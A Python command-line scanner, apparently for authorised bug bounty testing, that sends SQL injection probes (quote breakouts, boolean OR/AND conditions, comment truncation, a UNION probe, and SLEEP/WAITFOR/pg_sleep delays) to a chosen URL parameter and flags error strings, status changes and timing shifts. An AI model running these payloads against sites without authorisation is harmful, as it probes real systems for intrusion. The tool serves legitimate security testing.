#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════╗
║                    SQL INJECTION DETECTION TESTER                      ║
║                  For Authorized Bug Bounty Testing Only                ║
╠══════════════════════════════════════════════════════════════════════════╣
║  ⚠️  ETHICAL USE DISCLAIMER                                            ║
║                                                                        ║
║  This tool is designed EXCLUSIVELY for use on targets where you have   ║
║  EXPLICIT WRITTEN AUTHORIZATION to perform security testing.           ║
║                                                                        ║
║  • Only use on in-scope assets defined by the bug bounty program.      ║
║  • Report all findings responsibly via the program's platform.         ║
║  • Do NOT use on systems you do not own or have permission to test.    ║
║  • Do NOT use for unauthorized access, data exfiltration, or harm.    ║
║  • If you are unsure whether a target is in scope, STOP and verify.   ║
║                                                                        ║
║  Unauthorized use of this tool may violate laws including the CFAA,    ║
║  Computer Misuse Act, and similar statutes in your jurisdiction.       ║
║                                                                        ║
║  The author assumes NO liability for misuse of this tool.              ║
╚══════════════════════════════════════════════════════════════════════════╝

Usage:
    python sqli_tester.py --url "https://target.com/search" --param "q" --method GET
    python sqli_tester.py --url "https://target.com/login" --param "username" --method POST --content-type form
    python sqli_tester.py --url "https://target.com/api/user" --param "id" --method GET --cookie "session=abc123"
    python sqli_tester.py --url "https://target.com/search" --param "q" --method GET --time-based --delay 2

Author: Ethical Pentesting Script (Educational)
License: MIT — Use responsibly.
"""

import argparse
import json
import logging
import os
import sys
import time
from datetime import datetime
from typing import Optional

try:
    import requests
    from requests.exceptions import RequestException, Timeout
except ImportError:
    print("[!] The 'requests' library is required. Install it with:")
    print("    pip install requests")
    sys.exit(1)


# ─────────────────────────────────────────────────────────────────────────────
# Configuration & Constants
# ─────────────────────────────────────────────────────────────────────────────

# SQL error keywords present in responses that suggest a vulnerability.
# These are database-specific error strings commonly leaked in error pages.
SQL_ERROR_INDICATORS = [
    # MySQL
    "you have an error in your sql syntax",
    "warning: mysql",
    "unclosed quotation mark",
    "mysql_fetch",
    "mysql_num_rows",
    "mysql_query",
    # PostgreSQL
    "postgresql",
    "pg_query",
    "pg_exec",
    "unterminated quoted string",
    # MS SQL Server
    "microsoft ole db provider for sql server",
    "unclosed quotation mark after the character string",
    "mssql_query",
    "[microsoft][odbc sql server driver]",
    # Oracle
    "ora-00933",
    "ora-01756",
    "ora-",
    "oracle error",
    # SQLite
    "sqlite3.operationalerror",
    "sqlite_error",
    "near \"",
    # Generic
    "sql syntax",
    "sql error",
    "syntax error",
    "unexpected end of sql",
    "invalid query",
    "odbc drivers error",
    "quoted string not properly terminated",
    "division by zero",
]

# ─────────────────────────────────────────────────────────────────────────────
# Payload Definitions
# ─────────────────────────────────────────────────────────────────────────────

# Core detection payloads — these are classic, non-destructive probes
# designed to detect SQL injection entry points. They do NOT dump data,
# enumerate tables, or perform any exploitation.
DETECTION_PAYLOADS = [
    # ── Basic breakout: unclosed single quote triggers SQL syntax errors ──
    {
        "name": "Single Quote Breakout",
        "payload": "'",
        "description": "Unclosed quote — triggers syntax error if input is unsanitized.",
    },
    {
        "name": "Double Single Quote",
        "payload": "''",
        "description": "Escaped quote — may cause different behavior than single quote.",
    },
    {
        "name": "Numeric Breakout",
        "payload": "1'",
        "description": "Number followed by quote — common for integer-type parameters.",
    },
    # ── Boolean-based: true/false conditions reveal injection points ──
    {
        "name": "Boolean OR True",
        "payload": "' OR '1'='1",
        "description": "Always-true condition — if response changes, param is injectable.",
    },
    {
        "name": "Boolean OR False",
        "payload": "' OR '1'='2",
        "description": "Always-false condition — compare with OR-true to confirm behavior.",
    },
    {
        "name": "Boolean AND True",
        "payload": "' AND '1'='1",
        "description": "AND true — response should match normal if injectable.",
    },
    {
        "name": "Boolean AND False",
        "payload": "' AND '1'='2",
        "description": "AND false — response should differ from AND-true if injectable.",
    },
    # ── Comment-based: truncate the rest of the SQL query ──
    {
        "name": "Comment Dash",
        "payload": "' --",
        "description": "Closes quote and comments out remaining SQL (MySQL/MSSQL/PgSQL).",
    },
    {
        "name": "Comment Hash",
        "payload": "' #",
        "description": "Closes quote and comments out remaining SQL (MySQL-specific).",
    },
    {
        "name": "Comment Block",
        "payload": "' /*",
        "description": "Opens block comment after closing quote.",
    },
    # ── Error-based: provoke verbose error messages ──
    {
        "name": "Unclosed Parenthesis",
        "payload": "' OR (1=1",
        "description": "Unclosed parenthesis — may produce detailed SQL errors.",
    },
    {
        "name": "UNION Probe",
        "payload": "' UNION SELECT NULL--",
        "description": "Basic UNION probe — detects column-count mismatches or UNION support.",
    },
]

# Time-based blind payloads — only used with --time-based flag.
# These cause the DB to pause (SLEEP/WAITFOR/pg_sleep) if the injection
# succeeds, allowing detection via response-time analysis.
TIME_BASED_PAYLOADS = [
    {
        "name": "MySQL SLEEP",
        "payload": "' AND SLEEP(5)--",
        "description": "MySQL time-based blind — 5-second delay if injectable.",
    },
    {
        "name": "MSSQL WAITFOR",
        "payload": "'; WAITFOR DELAY '0:0:5'--",
        "description": "MSSQL time-based blind — 5-second delay if injectable.",
    },
    {
        "name": "PostgreSQL pg_sleep",
        "payload": "' AND pg_sleep(5)--",
        "description": "PostgreSQL time-based blind — 5-second delay if injectable.",
    },
]


# ─────────────────────────────────────────────────────────────────────────────
# Logger Setup
# ─────────────────────────────────────────────────────────────────────────────

def setup_logger(log_file: Optional[str] = None) -> logging.Logger:
    """
    Configure logging to console (always) and optionally to a file.
    Logs capture test metadata but NOT sensitive response bodies.
    """
    logger = logging.getLogger("sqli_tester")
    logger.setLevel(logging.DEBUG)

    formatter = logging.Formatter(
        "[%(asctime)s] %(levelname)-8s %(message)s",
        datefmt="%Y-%m-%d %H:%M:%S",
    )

    # Console handler
    console = logging.StreamHandler(sys.stdout)
    console.setLevel(logging.INFO)
    console.setFormatter(formatter)
    logger.addHandler(console)

    # File handler (optional)
    if log_file:
        fh = logging.FileHandler(log_file, encoding="utf-8")
        fh.setLevel(logging.DEBUG)
        fh.setFormatter(formatter)
        logger.addHandler(fh)

    return logger


# ─────────────────────────────────────────────────────────────────────────────
# Core Testing Engine
# ─────────────────────────────────────────────────────────────────────────────

class SQLiTester:
    """
    Core engine for SQL injection detection testing.

    This class handles:
    - Sending baseline (clean) requests
    - Iterating through detection payloads
    - Analyzing responses for vulnerability indicators
    - Rate limiting between requests
    - Reporting results
    """

    def __init__(
        self,
        url: str,
        param: str,
        method: str = "GET",
        content_type: str = "form",
        headers: Optional[dict] = None,
        cookies: Optional[dict] = None,
        delay: float = 1.5,
        timeout: int = 15,
        include_time_based: bool = False,
        custom_payloads: Optional[list] = None,
        logger: Optional[logging.Logger] = None,
    ):
        self.url = url
        self.param = param
        self.method = method.upper()
        self.content_type = content_type.lower()
        self.headers = headers or {}
        self.cookies = cookies or {}
        self.delay = delay
        self.timeout = timeout
        self.include_time_based = include_time_based
        self.logger = logger or setup_logger()

        # Build payload list
        self.payloads = list(DETECTION_PAYLOADS)
        if include_time_based:
            self.payloads.extend(TIME_BASED_PAYLOADS)
        if custom_payloads:
            self.payloads.extend(custom_payloads)

        # Baseline metrics (populated by _get_baseline)
        self.baseline_status = None
        self.baseline_length = None
        self.baseline_time = None

        # Collected results
        self.results = []

    def _send_request(self, payload_value: str) -> dict:
        """
        Send a single HTTP request with the given payload injected into
        the target parameter. Returns a dict with response metadata.
        """
        result = {
            "payload": payload_value,
            "status_code": None,
            "response_length": None,
            "response_time": None,
            "error": None,
            "body_snippet": "",
        }

        try:
            start = time.time()

            if self.method == "GET":
                resp = requests.get(
                    self.url,
                    params={self.param: payload_value},
                    headers=self.headers,
                    cookies=self.cookies,
                    timeout=self.timeout,
                    allow_redirects=True,
                    verify=True,
                )
            elif self.method == "POST":
                if self.content_type == "json":
                    resp = requests.post(
                        self.url,
                        json={self.param: payload_value},
                        headers=self.headers,
                        cookies=self.cookies,
                        timeout=self.timeout,
                        allow_redirects=True,
                        verify=True,
                    )
                else:
                    resp = requests.post(
                        self.url,
                        data={self.param: payload_value},
                        headers=self.headers,
                        cookies=self.cookies,
                        timeout=self.timeout,
                        allow_redirects=True,
                        verify=True,
                    )
            else:
                result["error"] = f"Unsupported HTTP method: {self.method}"
                return result

            elapsed = time.time() - start

            result["status_code"] = resp.status_code
            result["response_length"] = len(resp.text)
            result["response_time"] = round(elapsed, 3)
            # Capture a small snippet for error detection (no sensitive data)
            result["body_snippet"] = resp.text[:500]

        except Timeout:
            elapsed = time.time() - start
            result["response_time"] = round(elapsed, 3)
            result["error"] = "Request timed out (may indicate time-based blind SQLi)"
        except RequestException as e:
            result["error"] = str(e)

        return result

    def _get_baseline(self) -> bool:
        """
        Send a clean (non-malicious) request to establish baseline
        response metrics. All subsequent payload responses are compared
        against this baseline.
        """
        self.logger.info("━" * 60)
        self.logger.info("📊 Establishing baseline with clean request...")

        baseline = self._send_request("test123")

        if baseline["error"]:
            self.logger.error(f"   Baseline request failed: {baseline['error']}")
            return False

        self.baseline_status = baseline["status_code"]
        self.baseline_length = baseline["response_length"]
        self.baseline_time = baseline["response_time"]

        self.logger.info(f"   Status: {self.baseline_status}")
        self.logger.info(f"   Length: {self.baseline_length} chars")
        self.logger.info(f"   Time:   {self.baseline_time}s")
        self.logger.info("━" * 60)
        return True

    def _check_sql_errors(self, body: str) -> list:
        """
        Scan the response body for common SQL error keywords.
        Returns a list of matched indicator strings.
        """
        body_lower = body.lower()
        return [kw for kw in SQL_ERROR_INDICATORS if kw in body_lower]

    def _analyze_response(self, payload_info: dict, response: dict) -> dict:
        """
        Analyze a payload's response against the baseline to determine
        the likelihood of a SQL injection vulnerability.

        Scoring:
        - SQL error keywords found     → strong signal
        - HTTP 500 (baseline was 200)   → moderate signal
        - Large response-length delta   → moderate signal
        - Significant time delay        → strong signal (time-based)
        """
        analysis = {
            "payload_name": payload_info["name"],
            "payload_value": payload_info["payload"],
            "description": payload_info["description"],
            "verdict": "LIKELY SAFE",
            "confidence": "low",
            "indicators": [],
        }

        if response["error"] and "timed out" in response["error"].lower():
            analysis["indicators"].append("⏱  Request timed out (possible time-based blind)")
            analysis["verdict"] = "POSSIBLE VULN"
            analysis["confidence"] = "medium"
            return analysis
        elif response["error"]:
            analysis["indicators"].append(f"❌ Request error: {response['error']}")
            analysis["verdict"] = "INCONCLUSIVE"
            return analysis

        # Check 1: SQL error keywords in response body
        sql_errors = self._check_sql_errors(response["body_snippet"])
        if sql_errors:
            analysis["indicators"].append(
                f"🔴 SQL error keywords found: {', '.join(sql_errors[:5])}"
            )
            analysis["verdict"] = "POSSIBLE VULN"
            analysis["confidence"] = "high"

        # Check 2: Status code anomaly (e.g., 500 when baseline was 200)
        if response["status_code"] and self.baseline_status:
            if response["status_code"] >= 500 and self.baseline_status < 500:
                analysis["indicators"].append(
                    f"🟠 Server error: {response['status_code']} "
                    f"(baseline was {self.baseline_status})"
                )
                if analysis["verdict"] != "POSSIBLE VULN":
                    analysis["verdict"] = "POSSIBLE VULN"
                    analysis["confidence"] = "medium"

        # Check 3: Response length delta
        if response["response_length"] is not None and self.baseline_length:
            delta = abs(response["response_length"] - self.baseline_length)
            ratio = delta / max(self.baseline_length, 1)
            if ratio > 0.3:  # >30% change in response size
                analysis["indicators"].append(
                    f"🟡 Response length shifted by {delta} chars "
                    f"({ratio:.0%} change from baseline)"
                )
                if analysis["verdict"] == "LIKELY SAFE":
                    analysis["verdict"] = "INCONCLUSIVE"
                    analysis["confidence"] = "low"

        # Check 4: Time-based delay (for blind injection detection)
        if response["response_time"] is not None and self.baseline_time:
            time_delta = response["response_time"] - self.baseline_time
            if time_delta > 4.0:  # Payloads use SLEEP(5)
                analysis["indicators"].append(
                    f"🔴 Significant delay: {response['response_time']}s "
                    f"(baseline was {self.baseline_time}s, delta={time_delta:.1f}s)"
                )
                analysis["verdict"] = "POSSIBLE VULN"
                analysis["confidence"] = "high"

        if not analysis["indicators"]:
            analysis["indicators"].append("✅ No anomalies detected")

        return analysis

    def run(self):
        """
        Execute the full testing cycle:
        1. Print disclaimer
        2. Establish baseline
        3. Send each payload with rate limiting
        4. Analyze and report results
        """
        self._print_disclaimer()
        self._print_config()

        # Establish baseline
        if not self._get_baseline():
            self.logger.error("Cannot proceed without a valid baseline. Exiting.")
            return

        total = len(self.payloads)
        self.logger.info(f"🚀 Starting test with {total} payloads...\n")

        for i, payload_info in enumerate(self.payloads, 1):
            self.logger.info(f"── Payload [{i}/{total}]: {payload_info['name']} ──")
            self.logger.info(f"   Value: {payload_info['payload']}")
            self.logger.info(f"   Why:   {payload_info['description']}")

            # Send request
            response = self._send_request(payload_info["payload"])

            # Analyze
            analysis = self._analyze_response(payload_info, response)
            self.results.append(analysis)

            # Print result
            verdict_icon = {
                "POSSIBLE VULN": "🔴",
                "INCONCLUSIVE": "🟡",
                "LIKELY SAFE": "🟢",
            }.get(analysis["verdict"], "⚪")

            self.logger.info(
                f"   Result: {verdict_icon} {analysis['verdict']} "
                f"(confidence: {analysis['confidence']})"
            )
            for ind in analysis["indicators"]:
                self.logger.info(f"   {ind}")

            if response["status_code"]:
                self.logger.info(
                    f"   HTTP {response['status_code']} | "
                    f"{response['response_length']} chars | "
                    f"{response['response_time']}s"
                )
            self.logger.info("")

            # Rate limit — wait between requests to be polite
            if i < total:
                time.sleep(self.delay)

        # Summary
        self._print_summary()

    def _print_disclaimer(self):
        """Print the ethical use warning banner."""
        banner = """
╔══════════════════════════════════════════════════════════════════════════╗
║                    SQL INJECTION DETECTION TESTER                      ║
║                  For Authorized Bug Bounty Testing Only                ║
╠══════════════════════════════════════════════════════════════════════════╣
║                                                                        ║
║   ⚠️   USE ONLY ON AUTHORIZED TARGETS.                                 ║
║   ⚠️   REPORT FINDINGS RESPONSIBLY VIA THE BUG BOUNTY PLATFORM.       ║
║   ⚠️   IF UNSURE ABOUT SCOPE, STOP AND CHECK PROGRAM RULES.           ║
║                                                                        ║
║   This tool performs detection ONLY. It does NOT:                       ║
║   • Dump database contents                                            ║
║   • Enumerate tables, columns, or users                               ║
║   • Exploit vulnerabilities                                           ║
║   • Bypass authentication                                             ║
║                                                                        ║
╚══════════════════════════════════════════════════════════════════════════╝
"""
        print(banner)

    def _print_config(self):
        """Print the current test configuration."""
        self.logger.info("📋 Test Configuration:")
        self.logger.info(f"   Target URL:   {self.url}")
        self.logger.info(f"   Parameter:    {self.param}")
        self.logger.info(f"   Method:       {self.method}")
        self.logger.info(f"   Content-Type: {self.content_type}")
        self.logger.info(f"   Delay:        {self.delay}s between requests")
        self.logger.info(f"   Timeout:      {self.timeout}s per request")
        self.logger.info(f"   Time-based:   {'enabled' if self.include_time_based else 'disabled'}")
        self.logger.info(f"   Payloads:     {len(self.payloads)}")
        if self.cookies:
            self.logger.info(f"   Cookies:      {len(self.cookies)} cookie(s) set")
        if self.headers:
            self.logger.info(f"   Headers:      {len(self.headers)} custom header(s)")
        self.logger.info("")

    def _print_summary(self):
        """Print a summary report of all test results."""
        vulns = [r for r in self.results if r["verdict"] == "POSSIBLE VULN"]
        inconclusive = [r for r in self.results if r["verdict"] == "INCONCLUSIVE"]
        safe = [r for r in self.results if r["verdict"] == "LIKELY SAFE"]

        self.logger.info("=" * 60)
        self.logger.info("📊 SUMMARY REPORT")
        self.logger.info("=" * 60)
        self.logger.info(f"   Total payloads tested:  {len(self.results)}")
        self.logger.info(f"   🔴 Possible vulns:      {len(vulns)}")
        self.logger.info(f"   🟡 Inconclusive:        {len(inconclusive)}")
        self.logger.info(f"   🟢 Likely safe:         {len(safe)}")
        self.logger.info("")

        if vulns:
            self.logger.info("🔴 POSSIBLE VULNERABILITIES DETECTED:")
            for v in vulns:
                self.logger.info(
                    f"   • [{v['confidence'].upper()}] {v['payload_name']}: "
                    f"{v['payload_value']}"
                )
                for ind in v["indicators"]:
                    self.logger.info(f"     {ind}")
            self.logger.info("")
            self.logger.info(
                "⚠️  NEXT STEPS: Manually verify these findings. Do NOT "
                "attempt automated exploitation. Report via the bug bounty "
                "platform with reproduction steps."
            )
        elif inconclusive:
            self.logger.info(
                "🟡 Some results were inconclusive. Manual review recommended."
            )
        else:
            self.logger.info(
                "🟢 No obvious SQL injection indicators found for the tested parameter."
            )

        self.logger.info("")
        self.logger.info(
            "💡 Remember: This is a detection tool only. False positives and "
            "false negatives are possible. Always validate findings manually."
        )
        self.logger.info("=" * 60)


# ─────────────────────────────────────────────────────────────────────────────
# CLI Argument Parser
# ─────────────────────────────────────────────────────────────────────────────

def parse_cookies(cookie_string: str) -> dict:
    """Parse a cookie string like 'session=abc; token=xyz' into a dict."""
    cookies = {}
    if not cookie_string:
        return cookies
    for pair in cookie_string.split(";"):
        pair = pair.strip()
        if "=" in pair:
            key, value = pair.split("=", 1)
            cookies[key.strip()] = value.strip()
    return cookies


def parse_headers(header_list: list) -> dict:
    """Parse a list of 'Key: Value' strings into a dict."""
    headers = {}
    if not header_list:
        return headers
    for h in header_list:
        if ":" in h:
            key, value = h.split(":", 1)
            headers[key.strip()] = value.strip()
    return headers


def build_parser() -> argparse.ArgumentParser:
    """Build the CLI argument parser."""
    parser = argparse.ArgumentParser(
        description=(
            "SQL Injection Detection Tester — Ethical Bug Bounty Tool\n"
            "Only use on authorized, in-scope targets."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "Examples:\n"
            '  %(prog)s --url "https://target.com/search" --param "q" --method GET\n'
            '  %(prog)s --url "https://target.com/login" --param "user" --method POST\n'
            '  %(prog)s --url "https://target.com/api" --param "id" --method GET '
            '--cookie "session=abc123" --time-based\n'
        ),
    )

    # Required arguments
    parser.add_argument(
        "--url",
        required=True,
        help="Target URL endpoint to test (e.g., https://target.com/search)",
    )
    parser.add_argument(
        "--param",
        required=True,
        help="Name of the parameter to inject into (e.g., 'q', 'id', 'username')",
    )

    # Optional arguments
    parser.add_argument(
        "--method",
        choices=["GET", "POST"],
        default="GET",
        help="HTTP method to use (default: GET)",
    )
    parser.add_argument(
        "--content-type",
        choices=["form", "json"],
        default="form",
        help="POST body format: 'form' (application/x-www-form-urlencoded) "
             "or 'json' (application/json). Only relevant for POST. (default: form)",
    )
    parser.add_argument(
        "--cookie",
        default="",
        help='Cookies as a string, e.g., "session=abc123; token=xyz"',
    )
    parser.add_argument(
        "--header",
        action="append",
        default=[],
        help='Custom header as "Key: Value". Can be specified multiple times.',
    )
    parser.add_argument(
        "--delay",
        type=float,
        default=1.5,
        help="Delay in seconds between payloads (default: 1.5)",
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=15,
        help="Request timeout in seconds (default: 15)",
    )
    parser.add_argument(
        "--time-based",
        action="store_true",
        help="Include time-based blind SQLi payloads (SLEEP/WAITFOR/pg_sleep)",
    )
    parser.add_argument(
        "--log-file",
        default=None,
        help="Path to save log output (plain text, no sensitive data).",
    )
    parser.add_argument(
        "--payload-file",
        default=None,
        help="Path to a JSON file with custom payloads. Format: "
             '[{"name": "...", "payload": "...", "description": "..."}]',
    )

    return parser


# ─────────────────────────────────────────────────────────────────────────────
# Main Entry Point
# ─────────────────────────────────────────────────────────────────────────────

def main():
    parser = build_parser()
    args = parser.parse_args()

    # Parse cookies and headers
    cookies = parse_cookies(args.cookie)
    headers = parse_headers(args.header)

    # Load custom payloads if provided
    custom_payloads = None
    if args.payload_file:
        try:
            with open(args.payload_file, "r") as f:
                custom_payloads = json.load(f)
            print(f"[+] Loaded {len(custom_payloads)} custom payloads from {args.payload_file}")
        except (IOError, json.JSONDecodeError) as e:
            print(f"[!] Error loading payload file: {e}")
            sys.exit(1)

    # Setup logger
    logger = setup_logger(log_file=args.log_file)

    # Create tester instance
    tester = SQLiTester(
        url=args.url,
        param=args.param,
        method=args.method,
        content_type=args.content_type,
        headers=headers,
        cookies=cookies,
        delay=args.delay,
        timeout=args.timeout,
        include_time_based=args.time_based,
        custom_payloads=custom_payloads,
        logger=logger,
    )

    # Run tests
    tester.run()


if __name__ == "__main__":
    main()
